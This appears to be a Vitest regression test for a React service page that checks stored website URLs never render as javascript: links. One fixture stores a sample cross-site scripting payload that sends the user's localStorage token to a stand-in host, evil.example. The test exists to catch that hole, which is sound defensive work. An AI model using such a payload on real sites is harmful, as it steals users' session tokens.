import { describe, it, expect, vi } from 'vitest';
import { render, screen } from '@testing-library/react';

// A service coordinator can save any text as a service's website, and the API stored
// it unchecked. The service page rendered it as <a href={website}>. The OWASP review
// (2026-12-14) stored "javascript:..." there. React 19 swaps such a URL for one that
// throws, so the click does nothing today, but the page still renders a javascript:
// link from stored data and relies on React to defuse it.
//
// What must hold: a link built from stored data opens a web page, an email or a call,
// never a script.

const SAFE_SCHEMES = new Set(['http:', 'https:', 'mailto:', 'tel:']);
let storedWebsite = '';

vi.mock('@/contexts/HierarchicalPermissionContext', () => ({
  usePermissions: () => ({ user: { id: 'u1' }, loading: false, hasPermission: () => true }),
}));
vi.mock('@/contexts/ToastContext', () => ({ useToast: () => ({ error: vi.fn(), success: vi.fn() }) }));
vi.mock('@/components/AdminLayout', () => ({
  default: ({ children }: { children: React.ReactNode }) => <>{children}</>,
}));
vi.mock('next/navigation', () => ({
  useParams: () => ({ id: 's1' }),
  useRouter: () => ({ push: vi.fn() }),
}));
vi.mock('@/lib/serviceManagement', () => ({
  serviceManagement: {
    getServiceDetails: async () => ({
      service: {
        _id: 's1',
        name: 'Food Pantry',
        type: 'food_pantry',
        status: 'active',
        contactInfo: { website: storedWebsite },
        createdAt: '2026-01-01T00:00:00.000Z',
        updatedAt: '2026-02-01T00:00:00.000Z',
      },
      events: [],
      permissions: { canUpdate: true, canDelete: true, canManage: true },
    }),
  },
}));

const { default: ServiceDetailPage } = await import('./[id]/page');

// Every link and embedded frame on the page whose scheme is not a web page, email or call.
function linksThatRunCode(): string[] {
  const targets = [
    ...Array.from(document.querySelectorAll('a[href]'), (a) => a.getAttribute('href') ?? ''),
    ...Array.from(document.querySelectorAll('iframe[src]'), (f) => f.getAttribute('src') ?? ''),
  ];
  return targets.filter((target) => {
    try {
      return !SAFE_SCHEMES.has(new URL(target, window.location.href).protocol);
    } catch {
      return false; // the browser cannot follow a URL it cannot parse
    }
  });
}

describe('service page: the website link', () => {
  it('renders no javascript: link for a stored javascript: website', async () => {
    storedWebsite = "javascript:fetch('//evil.example/?t='+localStorage.getItem('token'))";

    render(<ServiceDetailPage />);
    await screen.findAllByText('Food Pantry');

    expect(linksThatRunCode()).toEqual([]);
  });

  it('links a stored https website', async () => {
    storedWebsite = 'https://foodpantry.example.org';

    render(<ServiceDetailPage />);
    await screen.findAllByText('Food Pantry');

    expect(screen.getByText('foodpantry.example.org').closest('a')?.getAttribute('href')).toBe(
      'https://foodpantry.example.org',
    );
    expect(linksThatRunCode()).toEqual([]);
  });
});
